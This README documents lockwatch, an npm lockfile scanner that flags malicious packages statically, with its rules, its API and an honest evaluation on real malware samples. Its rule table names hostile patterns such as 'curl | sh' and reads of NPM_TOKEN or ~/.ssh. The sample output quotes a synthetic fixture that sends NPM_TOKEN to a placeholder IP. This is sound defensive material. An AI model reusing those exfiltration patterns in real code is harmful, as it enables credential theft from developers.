<p align="center">
  <img src="docs/img/hero.svg" alt="lockwatch: find the malicious npm package in your lockfile before npm install runs it" width="880">
</p>

<p align="center">
  <a href="https://github.com/steve-alex999/lockwatch/actions/workflows/ci.yml"><img alt="CI" src="https://github.com/steve-alex999/lockwatch/actions/workflows/ci.yml/badge.svg?branch=main"></a>
  <a href="https://github.com/steve-alex999/lockwatch/releases"><img alt="Release" src="https://img.shields.io/github/v/release/steve-alex999/lockwatch?color=257de0"></a>
  <a href="LICENSE"><img alt="License: MIT" src="https://img.shields.io/badge/license-MIT-257de0"></a>
</p>

<p align="center">
  <a href="#-the-problem">The problem</a> ·
  <a href="#-quick-start">Quick start</a> ·
  <a href="#-how-it-works">How it works</a> ·
  <a href="#-the-13-rules">The 13 rules</a> ·
  <a href="#-how-well-it-works">How well it works</a> ·
  <a href="#-development">Development</a>
</p>

**lockwatch** reads your `package-lock.json`, downloads every package it
resolves to, checks each one against the lockfile's integrity hash, and reads
its code for the things malicious packages do: run commands during install,
call home, steal tokens, hide their code, or impersonate a popular name. It
tells you which package, which file, which line, and why. It never runs any
of the code it reads.

## 🧨 The problem

When you run `npm install`, every package in the tree can run a script on
your machine, automatically and with your permissions. That is the main way
malicious npm packages work: a few lines in `postinstall` read your npm or
cloud tokens and send them somewhere. By the time you notice, it has already
run.

<p align="center">
  <img src="docs/img/why.svg" alt="Without lockwatch, npm install runs a postinstall script that reads your secrets and sends them out. With lockwatch, the lockfile is scanned first: every tarball is downloaded, verified and read without running it, and risky packages are flagged with file, line and evidence." width="880">
</p>

lockwatch moves the check to **before** the install, and makes it a step you
can put in CI: `lockwatch scan` exits with code 1 when a package reaches the
severity you choose.

## 🚀 Quick start

Requires Rust 1.97 or later.

```sh
cargo build --release
./target/release/lockwatch scan path/to/package-lock.json
./target/release/lockwatch scan package-lock.json --format json --out report.json
./target/release/lockwatch scan-package left-pad@1.3.0
./target/release/lockwatch scan-tarball some-package-1.0.0.tgz   # local file, or - for stdin
./target/release/lockwatch rules
```

Try it without the network on the committed fixtures:

```sh
./target/release/lockwatch scan fixtures/lockfiles/mixed.json \
  --offline --cache-dir fixtures/cache --now 2026-10-20T00:00:00Z
```

<details>
<summary><b>All options and exit codes</b></summary>

Options for `scan` and `scan-package`:

| Option | Default | Meaning |
|---|---|---|
| `--format json\|table` | `table` | Output format |
| `--out FILE` | stdout | Write the report to a file |
| `--concurrency N` | `16` | Parallel downloads |
| `--cache-dir DIR` | `$LOCKWATCH_CACHE_DIR`, else `~/.cache/lockwatch` | Tarball and metadata cache |
| `--fail-on high\|medium\|low\|critical\|none` | `high` | Severity that makes the exit code 1 |
| `--offline` | off | Cache only, no network |
| `--registry URL` | `https://registry.npmjs.org` | Registry for metadata and tarballs |
| `--timeout SECS` | `60` | Per-request timeout |
| `--now RFC3339` | current time | Evaluate time-based rules as of this time |

`scan-tarball` scans a package tarball you already have (or one piped in on
stdin). It reads the name and version from its `package.json` unless
`--name`/`--package-version` are given, checks `--integrity` if given (LW012),
and only contacts the registry with `--metadata` (for LW009/LW010).

Exit codes: `0` nothing at or above `--fail-on`; `1` findings at or above it;
`2` tool error, or some packages could not be scanned (listed under
`skipped` with `"error": true`).

Only `https` tarball URLs on `registry.npmjs.org`, `registry.yarnpkg.com` or
the `--registry` origin are fetched; anything else is listed as skipped. This
keeps an uploaded lockfile from making the API request internal URLs.

</details>

<details>
<summary><b>Sample output</b> (from the test fixtures)</summary>

From `lockwatch scan fixtures/lockfiles/mixed.json --offline --cache-dir fixtures/cache --now 2026-10-20T00:00:00Z`
(abridged; the full output is the snapshot in
`crates/lockwatch-cli/tests/snapshots/fixtures__mixed_table.snap`):

```
PACKAGE                     LEVEL     SCORE  RULES
lwfx-steal-env-token@1.0.0  critical    100  LW001, LW004, LW005
lwfx-curl-pipe-sh@1.0.0     high         63  LW001, LW002, LW004
lwfx-tampered@1.0.0         high         60  LW012
lwfx-cp-in-helper@1.0.0     medium       33  LW001, LW003
lwfx-obf-entropy@1.0.0      low          24  LW006, LW007
expresss@1.0.0              low          12  LW008
lwfx-new-maintainer@1.0.0   low          12  LW010
lwfx-fresh-release@1.0.0    none          3  LW009
lwfx-hidden-elf@1.0.0       none          3  LW011
lwfx-ok-node-gyp@1.0.0      none          0  LW001
(2 packages with no findings not shown)

Findings

  lwfx-steal-env-token@1.0.0 (critical, score 100)
    [high] LW004 i.js:6
        const req = https.request({ host: '203.0.113.22', port: 443, method: 'POST' });
        Install-time code makes a network request (https) and contains a hard-coded IP address (203.0.113.22).
    [critical] LW005 i.js:3
        npm: process.env.NPM_TOKEN,
        Reads the secret-looking environment variable NPM_TOKEN. The same install-time file uses the network, which is how stolen secrets are sent out.
  ...
```

The JSON report follows [docs/report.schema.json](docs/report.schema.json).

</details>

<details>
<summary><b>Run it as an HTTP API</b> (Docker)</summary>

```sh
docker compose up --build        # http://localhost:8080
curl localhost:8080/health
curl -X POST -H 'content-type: application/json' \
  --data-binary @package-lock.json localhost:8080/scan
curl -F "lockfile=@package-lock.json" localhost:8080/scan    # multipart upload
```

| Endpoint | Description |
|---|---|
| `POST /scan` | JSON body or multipart file, max 5 MB. 200 packages or fewer: scanned synchronously, `200` with the report (and an `x-scan-id` header). More: `202 {"id", "status": "queued"}`. Malformed input: `400 {"error": "..."}`; oversize: `413`; timeout: `504`; scanner failure: `502`. |
| `GET /scan/:id` | `{id, status: queued\|running\|done\|failed, created_at, updated_at, package_count, report?, error?}`; `404` for unknown or expired ids |
| `GET /rules` | Rule list (from `lockwatch rules --format json`) |
| `GET /health` | Liveness, whether the binary was found, its version, queue size |

The container runs as a non-root user with a read-only root filesystem and no
Linux capabilities. Behind a TLS-inspecting proxy, build with
`docker build --secret id=extra_ca,src=ca.pem .`.

### API configuration

| Variable | Default | Meaning |
|---|---|---|
| `PORT` | `8080` | HTTP port |
| `HOST` | `0.0.0.0` | Listen address |
| `LOCKWATCH_BIN` | `lockwatch` (on `PATH`) | Path of the Rust binary |
| `SCAN_TIMEOUT_MS` | `120000` | A scan is killed (SIGKILL) after this |
| `MAX_CONCURRENT_SCANS` | `2` | In-process queue limit |
| `DB_PATH` | `./lockwatch.db` | SQLite file for jobs and reports |
| `LOCKWATCH_CACHE_DIR` | (binary default) | Passed as `--cache-dir` |
| `LOCKWATCH_OFFLINE` | `false` | Pass `--offline` |
| `LOCKWATCH_REGISTRY` | (binary default) | Passed as `--registry` |
| `SYNC_MAX_PACKAGES` | `200` | Larger lockfiles become jobs |
| `MAX_UPLOAD_BYTES` | `5242880` | Upload limit |
| `RATE_LIMIT_MAX` / `RATE_LIMIT_WINDOW_MS` | `30` / `60000` | Requests per IP per window |
| `REPORT_TTL_DAYS` | `7` | Reports are deleted after this |
| `LOG_LEVEL` | `info` | pino log level (request bodies are never logged) |

Without Docker: `cd api && npm ci && npm run build && LOCKWATCH_BIN=../target/release/lockwatch npm start`
(Node 22 or later).

</details>

## 🔍 How it works

<p align="center">
  <img src="docs/img/pipeline.svg" alt="Five steps: read the lockfile, fetch and verify every tarball, unpack safely, analyse with 13 rules, score and report. Nothing is ever executed." width="880">
</p>

- **Verify before reading.** Each tarball must match the `integrity` hash in
  your lockfile, so what is scanned is exactly what `npm install` would
  install. Tarballs are cached by hash.
- **Unpack defensively.** Size, entry-count, path-traversal and symlink limits
  apply, because a malicious tarball can be built to attack the scanner too.
- **Parse once, check many times.** Each JavaScript file is parsed once with
  [oxc](https://oxc.rs) into plain "facts" (`child_process` calls, network
  modules, secret reads, `eval`, long strings...), and the twelve rules filter
  those facts. Downloads run concurrently on tokio; unpacking and analysis
  run on all cores with rayon.
- **Explain every finding.** Each one has a rule, a severity, the file and
  line, a short evidence snippet and a one-sentence explanation.

<p align="center">
  <img src="docs/img/score.svg" alt="Risk score from 0 to 100: none 0 to 9, low 10 to 29, medium 30 to 59, high 60 to 79, critical 80 to 100. A package counts as flagged from 30, medium. Each rule adds its worst finding once: critical 60, high 30, medium 12, low 3, plus 15 when network and secret access share a file." width="880">
</p>

<details>
<summary><b>Architecture</b> (CLI and API)</summary>

```
            +-------------------------+
 lockfile   |  Node API (Fastify, TS) |  spawn (no shell), timeout, size limits
 --POST-->  |  /scan  /scan/:id       | ---------------------------+
            |  SQLite job + result store                           |
            +-------------------------+                            v
                                                     +---------------------------+
                                                     |  Rust CLI: lockwatch       |
                                                     |  1 parse lockfile          |
                                                     |  2 fetch tarballs (async)  |
                                                     |    verify SRI integrity    |
                                                     |    disk cache by integrity |
                                                     |  3 safe extract (limits)   |
                                                     |  4 run rules (parallel)    |
                                                     |  5 score + JSON report     |
                                                     +---------------------------+
```

Details: [docs/RULES.md](docs/RULES.md) and [docs/DECISIONS.md](docs/DECISIONS.md).

</details>

## 📋 The 13 rules

"Install-time" means code that runs during `npm install`: the install
scripts, the files they run, and the files those require. "On import" means
the code `main`, `exports` and `bin` run. Full definitions,
examples and known false positives: [docs/RULES.md](docs/RULES.md).

| Rule | Catches | Severity |
|---|---|---|
| **LW001** Install script | The package runs something automatically when installed | ⚪ low |
| **LW002** Remote code | An install script downloads and runs code: `curl … \| sh`, encoded PowerShell, base64 piped into a shell | 🟠 high |
| **LW003** Starts programs | Install-time code calls `child_process` (`exec`, `spawn`, …), even through aliases or encoded names | 🟠 high |
| **LW004** Network at install | Install-time code uses `http`, `https`, `net`, `dns` or `fetch`, or an install script runs `curl`, `wget`, `nslookup`, `ping`… | 🟠 high |
| **LW005** Secrets | Reads tokens or keys (`NPM_TOKEN`, `AWS_*`, `~/.npmrc`, `~/.ssh`) | 🟠 high, 🔴 critical with LW004 |
| **LW006** Dynamic code | `eval` or `new Function` | 🟡 medium |
| **LW007** Obfuscation | High-entropy strings, heavy escapes, very long lines, `_0x` names | 🟡 medium |
| **LW008** Typosquat | A name very close to a popular package (`expresss`) | 🟡 medium |
| **LW009** Brand new | The version was published less than 7 days ago | ⚪ low |
| **LW010** New maintainer | This version was published by someone new | 🟡 medium |
| **LW011** Unexpected binary | An executable file the package does not explain | ⚪ low |
| **LW012** Tampered | The tarball does not match the lockfile's integrity hash | 🔴 critical |
| **LW013** Sends data out on import | Code that runs on import or as a command uses the network with a request-bin host, or a bare public IP plus secrets or host details (`os.hostname()`) | 🟠 high |

## 📊 How well it works

Measured, not claimed: every number below comes from a script in
[`eval/`](eval/) whose output is committed. "Flagged" means a risk level of
medium or above (score 30 or more).

<p align="center">
  <img src="docs/img/results.svg" alt="Bar chart with three versions: v0.1.0, with the LW004 change, and with LW013. Packages published to deliver malware, 2,000 samples from October: 46.1, 58.6 and 61.4 percent flagged. Malicious versions of real packages, 600 samples: 84.0, 84.8 and 84.8 percent. The same kind of package added to the dataset after October 9, 1,088 samples never used to design the rules: 18.1, 18.1 and 18.3 percent. False alarms: 2 of the 500 most downloaded npm packages (0.4 percent) with every version." width="880">
</p>

| | v0.1.0 (Oct 2026) | + LW004 change (Dec 9) | + LW013 (Dec 10) |
|---|---:|---:|---:|
| Packages published to deliver malware (2,000, Oct sample) | 922 (46.1%) | 1,173 (58.6%) | **1,227 (61.4%)** |
| Malicious versions of real packages (600, Oct sample) | 504 (84.0%) | 509 (84.8%) | **509 (84.8%)** |
| Published to deliver malware, **added after Oct 9** (1,088, never seen) | 197 (18.1%) | 197 (18.1%) | **199 (18.3%)** |
| False alarms on the 500 most downloaded packages | 2 (0.4%) | 2 (0.4%) | **2 (0.4%)** |

**Where the gains came from.** A [miss analysis](eval/results/malware/misses.md)
of the 1,078 packages published to deliver malware that v0.1.0 missed found
the largest fixable group: 257 whose install script calls `curl`, `wget`,
`nslookup` or `ping` (a common way to send the machine's details out) without
running downloaded code, which no rule looked for.
LW004 now does, and 243 of those 257 are flagged
([results](eval/results/malware/lw004/)). The same two popular packages are
the only false alarms before and after ([results](eval/results/lw004-top500/summary.md)).

**The test it had not seen: no gain, and a lower baseline.** The LW004 change
was designed from the October sample, so it was then tested on every npm
sample DataDog added from Oct 9 to Dec 9, 2026 (1,093 packages; the 5
compromised versions of real packages among them were all flagged). Both
versions flag exactly the same 197 of the 1,088 packages published to deliver
malware ([results](eval/results/malware/unseen/)). The
[miss analysis of that batch](eval/results/malware/unseen/lw004/misses.md)
shows why: the malware moved away from install scripts. Only 12% of the missed
packages have one (37% in October), and only 3 misses have a strong capability
in install-time code. Instead:

- 240 run their payload as a CLI command (`bin`), which lockwatch does not
  weigh as install-time code; one campaign (`@pilllesss`, 170 packages) is all
  of this kind.
- 140 run it on import, the gap already found in October.
- 252 show nothing a regular expression finds (one campaign, `@hd-team`, is
  134 of them), and 99 contain no code at all.

So the in-sample gain was real for the kind of malware it targeted but did not
carry over to this batch, which is dominated by a few campaigns with a
different shape (the 6 largest npm scopes are 498 of the 891 misses; these are not
independent samples).

**Second try: LW013, code that runs on import or as a command.** Designed
from the October sample's 278 "runs on import" misses (only the choice to
include `bin` came from the unseen batch), then frozen and tested once on the
unseen batch. It looks for a file reached from `main`, `exports` or `bin` that
uses the network and names a request-bin host, or a bare public IP address
plus secrets or host details. On the October sample it flags 54 more packages
(none lost); on the unseen batch only 2 more; on the top 500 it fires on
nothing ([results](eval/results/malware/lw013/)). The unseen batch's largest
campaign (`@pilllesss`, 170 packages) is a credential and wallet stealer
that runs from `bin`, but in 111 of its packages the data goes to a domain
name, not an IP address, and a static rule cannot tell an attacker's domain
from a legitimate one. The second largest (`@hd-team`, 134) shows no
capability a regular expression can find.

What this shows: rules written from one batch of npm malware gain a lot on
that batch and little on the next, because campaigns change shape. The
honest number for new malware is the unseen one.

<details>
<summary><b>Real malicious samples</b> (DataDog dataset, 2,600 packages; v0.1.0 detail)</summary>

A random sample (seed 20261012) of the npm part of DataDog's
[malicious-software-packages-dataset](https://github.com/DataDog/malicious-software-packages-dataset)
at commit `805fcd7`, scanned with `eval/malware/run_malware_eval.sh`. Samples
are downloaded, decrypted (in memory) and scanned only inside a container,
nothing is executed, and nothing but names and verdicts is kept
([eval/malware/README.md](eval/malware/README.md)). Each sample is scanned
as of its discovery date, with the registry metadata saved alongside it.
Full results: [eval/results/malware/summary.md](eval/results/malware/summary.md).

| Category | Samples | Flagged (medium+) | High or critical | Any finding except LW009 |
|---|---:|---:|---:|---:|
| `malicious_intent` (published to deliver malware) | 2000 | **922 (46.1%)** | 351 (17.6%) | 1464 (73.2%) |
| `compromised_lib` (malicious versions of real packages) | 600 | **504 (84.0%)** | 280 (46.7%) | 593 (98.8%) |

What this shows:
- Compromised versions of real packages are mostly caught: they add install
  scripts that run code, read secrets (LW005 on 54.5%) and obfuscate (LW007
  on 58.7%).
- Packages published to deliver malware are caught less than half the time.
  For 524 of the 2000, the only finding was LW009 (very new version); 369
  more had an install script but nothing else. Code that runs when the
  package is `require`d, rather than at install time, is not covered by
  LW003/LW004, and that is the main gap to work on next.
- LW009 fired on almost every sample because they are scanned as of their
  discovery date; it adds 3 points, so it rarely changes whether a package is
  flagged.

</details>

<details>
<summary><b>False positives</b> (500 most downloaded npm packages; v0.1.0)</summary>

[eval/benign_top500.txt](eval/benign_top500.txt): the 500 most downloaded
packages (ranking from npm-high-impact 1.13.0, published 2026-06-08), each at
its latest version on 2026-10-11.

- Flagged: **2 of 500 (0.4%)**: `esbuild` (high: install script runs
  `execFileSync` and can download its binary with `https`) and `pnpm`
  (critical: install script spawns `node`, CLI reads `.npmrc`). Both really
  do these things; they are false positives in the sense that the packages
  are benign.
- With at least one finding of any severity: 163 of 500 (32.6%), mostly
  `low`/`medium` signals: install scripts (55), very new versions (49),
  dynamic code (31), obfuscation heuristics on bundled or generated files
  (31).
- The rules as specified flagged the same 2 packages; one change (LW010 and
  npm trusted publishing) reduced noise without changing that number. See
  "Tuning after the baseline evaluation" in [docs/DECISIONS.md](docs/DECISIONS.md)
  and [eval/results/baseline/](eval/results/baseline/).

</details>

<details>
<summary><b>Synthetic fixtures</b> (sanity check, not a benchmark; v0.1.0)</summary>

43 malicious and 14 benign packages written for this repo
([fixtures/README.md](fixtures/README.md)).

- Malicious fixtures flagged: **26 of 43 (60.5%)**; with at least one
  finding: 43 of 43 (100.0%). The 17 not flagged only show signals that score
  below 30 by design (a typosquat name alone, `eval` alone, an unexplained
  binary alone...).
- Benign fixtures flagged: **2 of 14** (`lwfx-ok-esbuild-like`,
  `lwfx-ok-sdk-api-key`; both model known false-positive classes on purpose).

| Rule | TP | FN | FP (benign) |
|---|---:|---:|---:|
| LW001 | 25 | 0 | 0 |
| LW002 | 8 | 0 | 0 |
| LW003 | 8 | 0 | 1 |
| LW004 | 9 | 0 | 1 |
| LW005 | 5 | 0 | 1 |
| LW006 | 5 | 0 | 1 |
| LW007 | 4 | 0 | 1 |
| LW008 | 4 | 0 | 0 |
| LW009 | 1 | 0 | 0 |
| LW010 | 1 | 0 | 0 |
| LW011 | 3 | 0 | 0 |
| LW012 | 1 | 0 | 0 |

</details>

<details>
<summary><b>Speed</b> (v0.1.0)</summary>

Per package (`lockwatch scan-package` as a separate process, wall clock,
including download, extraction and analysis), 500 packages:

| Cache | Median | p95 |
|---|---:|---:|
| cold | 117 ms | 476 ms |
| warm | 20 ms | 107 ms |

Whole lockfile ([eval/bench](eval/bench), 401 entries, 395 unique packages,
concurrency 16): **5949 ms** with a cold cache, **2583 ms** warm.

Machine: Intel Xeon @ 2.80 GHz, 4 logical CPUs, 15 GB RAM, Linux 6.18, rustc
1.97.0, in a cloud sandbox. Cold numbers depend heavily on the network.

</details>

### ⚖️ Honesty notes

- The fixtures and the rules were written by the same people, so the
  fixture results show the rules do what they were written to do; they say
  little about unseen malware. The real-sample numbers are the better guide,
  with their own bias: the dataset was labelled mostly with GuardDog's static
  rules, and many samples are near-copies from the same campaigns.
- Static analysis misses behaviour that only appears at runtime: code
  downloaded or decrypted while running, environment-dependent branches,
  anything built from data the scanner cannot evaluate.
- The obfuscation thresholds (entropy 5.0, 30% escapes, 5,000-character
  lines, `_0x` density) and the typosquat distances are heuristics, not
  tuned on a labelled dataset.
- The popular-package list is a snapshot (2026-10-11), and it lacks
  deprecated packages because of the data source; the top-500 ranking is from
  June 2026.
- The false-positive rate counts only packages reaching medium. A third of
  popular packages get at least one lower-severity finding.

## 🛠 Development

```sh
cargo fmt --all -- --check && cargo clippy --workspace --all-targets -- -D warnings
cargo test --workspace                       # unit, snapshot, schema, no-exec tests
cargo run -p lockwatch-core --example build_fixtures   # rebuild fixtures/cache and lockfiles
cd api && npm ci && npm run lint && npm test # API tests (integration tests use ../target/*/lockwatch)
eval/malware/run_malware_eval.sh             # real-malware evaluation (Docker; samples stay in the container)
eval/run_eval.sh                             # full evaluation (network; about 2 to 3 minutes here)
node scripts/build_popular.ts                # refresh data/popular.txt
node scripts/build_top500.ts                 # refresh eval/benign_top500.txt
```

CI (`.github/workflows/ci.yml`) runs the Rust checks and tests (with strace
for the no-exec test), checks that the committed fixtures match their
sources, lints and tests the API, runs the API integration tests against the
release binary, and builds and smoke-tests the Docker image.

```
crates/lockwatch-core/   library: lockfile, registry + cache, extract, analysis, rules, score, report
crates/lockwatch-cli/    the lockwatch binary and its end-to-end tests
api/                     Fastify service (src/, test/)
fixtures/                synthetic packages, generated cache and lockfiles
eval/                    top-500 list, benchmark lockfile, run_eval.sh, results/
scripts/                 data generators (popular list, top 500)
docs/                    RULES.md, DECISIONS.md, LEARNING.md, report.schema.json
```

Learning notes for every Rust and Node concept used are in
[docs/LEARNING.md](docs/LEARNING.md).

## 🤝 How this was built

The specification (goals, rules, report format, evaluation plan, acceptance
criteria) was written by Stephen Guzzarlapudi. The implementation, tests,
fixtures, evaluation scripts and documentation were written by Claude Code
(Anthropic's coding agent) working from that spec, recording its choices in
`docs/DECISIONS.md`. Review and testing by Stephen.

## License

MIT, see [LICENSE](LICENSE).
